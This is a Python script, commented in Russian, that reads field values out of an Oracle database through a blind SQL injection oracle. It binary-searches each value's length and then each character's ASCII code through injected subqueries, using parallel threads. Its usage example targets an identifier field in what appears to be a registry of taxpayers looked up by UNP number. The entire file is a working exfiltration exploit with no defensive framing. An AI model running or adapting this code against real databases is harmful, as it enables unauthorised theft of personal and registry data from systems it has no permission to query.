"""Чтение значения поля строки через скалярный подзапрос.

Годится для колонок, которых нет в области видимости внешнего запроса:
  (SELECT <col> FROM <table> WHERE <cond>)
Условие подставляется в payload, значение читается по ASCII-кодам —
кириллица в базе однобайтовая (cp1251), символ за символом.

    python3 read_field.py REESTRFL_RN IDENTNO "UNP='100682474'"
"""
import json
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from cporacle import truth  # noqa: E402

MAXLEN = 64


def inner_of(table, column, where):
    return "(SELECT %s FROM %s WHERE %s)" % (column, table, where)


def value_length(inner, hi=MAXLEN):
    """Длина значения: двоичный поиск по LENGTH."""
    lo = 0
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if truth('LENGTH(%s) BETWEEN %d AND %d' % (inner, mid, hi)):
            lo = mid
        else:
            hi = mid - 1
    if truth('LENGTH(%s) = %d' % (inner, lo)):
        return lo
    return 0


def ascii_char(inner, pos):
    """Символ в позиции pos по ASCII-коду (None — конец строки)."""
    probe = 'ASCII(SUBSTR(%s,%d,1)) BETWEEN %%d AND %%d' % (inner, pos)
    lo, hi = 32, 254
    while lo < hi:
        mid = (lo + hi) // 2
        if truth(probe % (lo, mid)):
            hi = mid
        else:
            lo = mid + 1
    if not truth('ASCII(SUBSTR(%s,%d,1)) = %d' % (inner, pos, lo)):
        return None
    return chr(lo)


def read_field(table, column, where, maxlen=MAXLEN, workers=8):
    inner = inner_of(table, column, where)
    length = value_length(inner, maxlen)
    if length <= 0:
        return ''
    with ThreadPoolExecutor(max_workers=workers) as pool:
        chars = list(pool.map(lambda p: ascii_char(inner, p), range(1, length + 1)))
    out = []
    for ch in chars:
        if ch is None:
            break
        out.append(ch)
    return ''.join(out)


if __name__ == '__main__':
    if len(sys.argv) < 4:
        raise SystemExit(__doc__)
    table, column = sys.argv[1].upper(), sys.argv[2].upper()
    where = sys.argv[3]
    value = read_field(table, column, where)
    print('%s.%s [%s] = %r' % (table, column, where, value))
    if '--save' in sys.argv:
        path = '/vercel/share/v0-project/data/grp/field_%s_%s.json' % (table, column)
        with open(path, 'w') as fh:
            json.dump({'table': table, 'column': column, 'where': where, 'value': value},
                      fh, ensure_ascii=False, indent=1)
        print('сохранено: %s' % path)
